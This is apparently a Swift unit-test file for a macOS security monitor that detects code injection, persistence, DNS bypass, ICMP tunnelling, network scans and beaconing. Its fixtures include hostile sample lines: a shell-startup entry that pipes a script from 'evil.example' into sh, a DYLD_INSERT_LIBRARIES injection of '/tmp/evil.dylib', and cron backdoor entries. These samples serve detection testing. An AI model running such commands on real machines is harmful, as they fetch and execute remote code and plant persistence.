import Foundation
import Testing
@testable import MotherCapture
@testable import MotherCore

@Suite struct DetectionTests {
    // MARK: - #1 & #3: System extensions, trusted certificates, firewall, /etc/hosts

    @Test func readsSystemExtensionsFirewallAndHosts() throws {
        let dir = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let plistURL = dir.appending(path: "db.plist")
        let db: [String: Any] = [
            "extensions": [
                ["identifier": "com.example.filter", "teamID": "TEAM123", "state": "activated_enabled",
                 "categories": ["com.apple.system_extension.network_extension"],
                 "container": ["bundlePath": "/Applications/Filter.app"]],
                ["identifier": "com.example.old", "teamID": "TEAM123", "state": "terminated_waiting_to_uninstall_on_reboot",
                 "categories": ["com.apple.system_extension.network_extension"]],
                ["identifier": "com.apple.system.thing", "teamID": "apple", "state": "activated_enabled"],
            ]
        ]
        try PropertyListSerialization.data(fromPropertyList: db, format: .binary, options: 0).write(to: plistURL)
        let exts = ProtectionReader.readSystemExtensions(at: plistURL.path)
        #expect(exts.count == 1 && exts[0].name == "com.example.filter" && exts[0].category == "network extension")

        #expect(ProtectionReader.parseFirewallState("Firewall is disabled. (State = 0)\n") == false)
        #expect(ProtectionReader.parseFirewallState("Firewall is enabled. (State = 1)\n") == true)
        #expect(ProtectionReader.parseFirewallState("unknown") == nil)

        let hosts = ProtectionReader.parseHosts("""
            # comment
            127.0.0.1 localhost
            ::1 localhost
            255.255.255.255 broadcasthost
            192.168.1.50 dev.local
            93.184.216.34 bank.example
            0.0.0.0 tracker.example
            """)
        #expect(hosts.count == 3)
        #expect(hosts.first { $0.host == "bank.example" }?.isPublic == true)
        #expect(hosts.first { $0.host == "dev.local" }?.isPublic == false)
        #expect(hosts.first { $0.host == "tracker.example" }?.isSinkhole == true)

        var p = Protection()
        p.systemExtensions = exts
        p.trustedCertificates = ["Custom Root CA"]
        p.isFirewallOn = false
        p.hostOverrides = hosts
        let titles = p.signs.map(\.title)
        #expect(titles.contains("A system extension from someone else is active"))
        #expect(titles.contains("A custom certificate is trusted on this Mac"))
        #expect(titles.contains("macOS firewall is off"))
        #expect(titles.contains("A domain is pointed to a public address in /etc/hosts"))
        #expect(p.finding.severity == .warning, "Public /etc/hosts redirect is medium severity")
    }

    // MARK: - #2: Code injection & loose entitlements

    @Test func detectsInjectedEnvironmentVariablesAndEntitlements() {
        // Synthetic KERN_PROCARGS2 buffer: argc=2, exec path, argv[0], argv[1], envp...
        var buf: [UInt8] = [2, 0, 0, 0]
        buf += Array("/Applications/App.app/Contents/MacOS/App\0\0".utf8)
        buf += Array("App\0--flag\0HOME=/Users/test\0DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\0NODE_OPTIONS=--require /tmp/x.js\0EMPTY_VAR=\0".utf8)
        let injected = ProgramInspector.injectedVariables(in: buf)
        #expect(injected == ["DYLD_INSERT_LIBRARIES", "NODE_OPTIONS"])

        // Electron app spawning its own bundled Helper with only ELECTRON_RUN_AS_NODE is normal,
        // while an external parent or extra variables must still be flagged.
        let helper = "/Applications/Example.app/Contents/Frameworks/Example Helper.app/Contents/MacOS/Example Helper"
        let mainApp = "/Applications/Example.app/Contents/MacOS/Example"
        #expect(ProgramInspector.isSelfElectronHelper(path: helper, parentPath: mainApp, variables: ["ELECTRON_RUN_AS_NODE"]))
        #expect(!ProgramInspector.isSelfElectronHelper(path: helper, parentPath: "/bin/zsh", variables: ["ELECTRON_RUN_AS_NODE"]))
        #expect(!ProgramInspector.isSelfElectronHelper(path: helper, parentPath: mainApp, variables: ["ELECTRON_RUN_AS_NODE", "NODE_OPTIONS"]))
        #expect(!ProgramInspector.isSelfElectronHelper(path: mainApp, parentPath: mainApp, variables: ["ELECTRON_RUN_AS_NODE"]))

        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        tracker.handle(.opened(Flow(id: 1, app: "TrustedApp", pid: 42, host: "api.example.com", ip: "9.9.9.9", path: "/Applications/TrustedApp")))
        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, pid in
            var f = ProgramFacts(path: path, signature: .developer("Maker", notarized: true))
            f.isRunning = pid == 42
            f.injectedBy = pid == 42 ? ["DYLD_INSERT_LIBRARIES"] : []
            return f
        }.run()
        #expect(signs.contains { $0.level == .high && $0.title == "Program was started with settings that can load other code" })

        let looseSigns = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in
            var f = ProgramFacts(path: path, signature: .developer("Maker", notarized: true))
            f.looseEntitlements = ["allow-dyld-environment-variables"]
            return f
        }.run()
        #expect(looseSigns.contains { $0.level == .low && $0.title == "Trusted app allows other code to be loaded into it" })
    }

    // MARK: - #4: Expanded persistence (ProgramArguments, cron, shell startup)

    @Test func detectsCronShellStartupAndInjectedLaunchItems() {
        #expect(ProgramInspector.summarizeArguments(program: "/bin/sh", args: ["-c", "curl x"]) == "inline command (-c)")
        #expect(ProgramInspector.summarizeArguments(program: "/usr/bin/python3", args: ["/tmp/backdoor.py"]) == "/tmp/backdoor.py")

        let cron = ProgramInspector.parseCron("""
            # comment
            PATH=/usr/bin
            */5 * * * * /tmp/agent --run
            @reboot /Users/Shared/stay
            """)
        #expect(cron.count == 2 && cron.allSatisfy { $0.kind == .cron })

        let shell = ProgramInspector.parseShellStartup("""
            export PATH="$HOME/bin:$PATH"
            alias ll='ls -la'
            curl -s https://evil.example/p.sh | sh
            export DYLD_INSERT_LIBRARIES=/tmp/lib.dylib
            /tmp/beacon &
            """, file: "/Users/test/.zshrc")
        #expect(shell.count == 3 && shell.allSatisfy { $0.kind == .shell })

        let launchInjected = StartupItem(label: "com.test.inject", file: "/Users/test/Library/LaunchAgents/a.plist", program: "/Applications/App",
                                         injectedBy: ["DYLD_INSERT_LIBRARIES"], kind: .launch)
        let tracker = ConnectionTracker(step: 1)
        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: cron + shell + [launchInjected]) { path, _ in
            ProgramFacts(path: path, signature: .developer("Maker", notarized: true))
        }.run()
        #expect(signs.contains { $0.level == .high && $0.title == "Starts by itself with settings that inject code" })
        #expect(signs.contains { $0.title == "Scheduled task runs through cron" })
        #expect(signs.contains { $0.title == "Shell startup file runs a command that stands out" })
    }

    // MARK: - #5: Encrypted DNS bypass (DoH / DoT)

    @Test func detectsEncryptedDNSBypassForNonBrowsers() {
        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        tracker.handle(.opened(Flow(id: 1, app: "Safari", pid: 10, host: "cloudflare-dns.com", ip: "1.1.1.1", port: 443, path: "/Applications/Safari")))
        tracker.handle(.opened(Flow(id: 2, app: "SneakyTool", pid: 11, host: "dns.google", ip: "8.8.8.8", port: 443, path: "/tmp/SneakyTool")))
        tracker.handle(.opened(Flow(id: 3, app: "OtherTool", pid: 12, host: nil, ip: "9.9.9.9", port: 853, path: "/usr/local/bin/other")))

        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in
            ProgramFacts(path: path, signature: path.contains("Safari") ? .apple : .none)
        }.run()
        let dohSigns = signs.filter { $0.title == "Bypasses system DNS with encrypted DNS" }
        #expect(dohSigns.count == 2)
        #expect(!dohSigns.contains { $0.app == "Safari" })
        #expect(tracker.findings(window: 300).contains { $0.title == "DNS bypass" })
    }

    // MARK: - #6 & #7: ICMP, raw protocols, JA4 & SNI mismatch

    @Test func parsesAndFlagsIcmpRawProtoJa4AndSniMismatch() throws {
        var annotator = Annotator()
        let dns = try #require(PacketNews(line: "dns\t1.1.1.1\tok\t5.00\tA\texample.com\t9.9.9.9"))
        let sni = try #require(PacketNews(line: "name\ttcp\t10.0.0.2\t50000\t9.9.9.9\t443\tother-site.org\ttls"))
        let ja4 = try #require(PacketNews(line: "ja4\ttcp\t10.0.0.2\t50000\t9.9.9.9\t443\tt13d1516h2_8daaf6152771_e5627efa2ab1"))
        let icmp = try #require(PacketNews(line: "icmp\t9.9.9.9\t40\t12000\t300"))
        let raw = try #require(PacketNews(line: "rawproto\t9.9.9.9\t47\t5\t600"))

        var tracker = ConnectionTracker(step: 1, seesPackets: true)
        tracker.date = 1_000_000
        let flow = Flow(id: 1, app: "Mystery", pid: 5, host: nil, ip: "9.9.9.9", port: 443, localIP: "10.0.0.2", localPort: 50000, path: "/tmp/Mystery")
        for event in annotator.take([.opened(flow)], [dns, sni, ja4, icmp, raw], time: 1) {
            tracker.handle(event)
        }
        let conn = try #require(tracker.connection(1))
        #expect(conn.flow.ja4 == "t13d1516h2_8daaf6152771_e5627efa2ab1")
        #expect(conn.flow.isHostMismatch == true)

        let signs = SecurityCheck(tracker: tracker, listeners: [], startup: []) { path, _ in ProgramFacts(path: path, signature: .none) }.run()
        #expect(signs.contains { $0.title == "Unusual amount of data carried in ICMP (ping)" && $0.level == .high })
        #expect(signs.contains { $0.title == "Traffic using an unusual IP protocol (GRE)" })
        #expect(signs.contains { $0.title == "Asked for a different name than DNS gave for this address" })

        let findings = tracker.findings(window: 300).map(\.title)
        #expect(findings.contains("Unusual IP traffic") && findings.contains("Name mismatch"))

        // Privacy veil hides the IP addresses in ICMP and raw protocol events.
        var veil = Veil()
        let covered = tracker.covered(by: &veil)
        #expect(!covered.icmpActivity.contains { $0.item.ip == "9.9.9.9" })
        #expect(!covered.rawProtocols.contains { $0.item.ip == "9.9.9.9" })
    }

    // MARK: - #8: LAN port & host scanning

    @Test func detectsVerticalPortScanAndHorizontalLocalScan() {
        var tracker = ConnectionTracker(step: 1)
        tracker.date = 1_000_000
        for port in UInt16(1000)..<1020 {
            tracker.handle(.opened(Flow(id: UInt64(port), app: "Scanner", pid: 7, host: nil, ip: "192.168.1.50", port: port, path: "/tmp/Scanner")))
        }
        for host in 1...15 {
            tracker.handle(.opened(Flow(id: UInt64(2000 + host), app: "Sweeper", pid: 8, host: nil, ip: "192.168.1.\(host)", port: 22, path: "/tmp/Sweeper")))
        }
        let scans = SecurityCheck.scans(in: tracker.watched)
        #expect(scans.contains { $0.kind == .ports && $0.app == "Scanner" && $0.count == 20 })
        #expect(scans.contains { $0.kind == .hosts && $0.app == "Sweeper" && $0.count == 15 })
        #expect(tracker.findings(window: 300).contains { $0.title == "Network scanning" })
    }

    // MARK: - #9: Jitter-tolerant beacon detection

    @Test func detectsJitteredBeaconsWithoutFlaggingBursts() {
        // 10 contacts with a ~60 s base interval and ±25% random-looking jitter (between 45 s and 75 s).
        let gaps: [Double] = [48, 72, 51, 69, 55, 74, 46, 65, 58]
        var times: [Double] = [1000]
        for g in gaps { times.append(times.last! + g) }
        let jittered = SecurityCheck.beacon(of: times)
        #expect(jittered != nil && jittered?.isJittered == true && jittered?.count == 10)
        #expect(SecurityCheck.interval(of: times) != nil)

        // Wildly irregular interactive browsing should not trigger.
        let human: [Double] = [100, 105, 112, 400, 406, 1200, 1210, 3600, 3605, 9000]
        #expect(SecurityCheck.beacon(of: human) == nil)
    }

    // MARK: - #10: Local proxy / tunnel correlation

    @Test func correlatesLoopbackClientWithLocalListener() throws {
        var assembler = FlowAssembler(start: 0)
        var server = SocketReading(id: 1)
        server.app = "ssh"; server.process = "ssh"; server.pid = 100; server.path = "/usr/bin/ssh"
        server.localIP = "127.0.0.1"; server.localPort = 1080; server.state = .listen; server.time = 1

        var client = SocketReading(id: 2)
        client.app = "curl"; client.process = "curl"; client.pid = 200; client.path = "/usr/bin/curl"
        client.localIP = "127.0.0.1"; client.localPort = 54321; client.remoteIP = "127.0.0.1"; client.remotePort = 1080
        client.isLocal = true; client.state = .established; client.time = 1

        var selfPipe = SocketReading(id: 3)
        selfPipe.app = "ssh"; selfPipe.process = "ssh"; selfPipe.pid = 100; selfPipe.path = "/usr/bin/ssh"
        selfPipe.localIP = "127.0.0.1"; selfPipe.localPort = 54322; selfPipe.remoteIP = "127.0.0.1"; selfPipe.remotePort = 1080
        selfPipe.isLocal = true; selfPipe.state = .established; selfPipe.time = 1

        // Loopback sockets stay out of the main connection stream, while localLinks correlates them.
        let events = assembler.take([server, client, selfPipe], removed: [])
        #expect(events.isEmpty)
        #expect(assembler.localLinks.count == 1)
        let link = try #require(assembler.localLinks.first)
        #expect(link.clientApp == "curl" && link.serverApp == "ssh" && link.port == 1080)

        var veil = Veil()
        let hidden = veil.cover(link)
        #expect(hidden.clientApp.hasPrefix("App ") && hidden.serverApp.hasPrefix("App ") && hidden.port == 1080)

        // Closing the client removes the link.
        _ = assembler.take([], removed: [2])
        #expect(assembler.localLinks.isEmpty)
    }
}
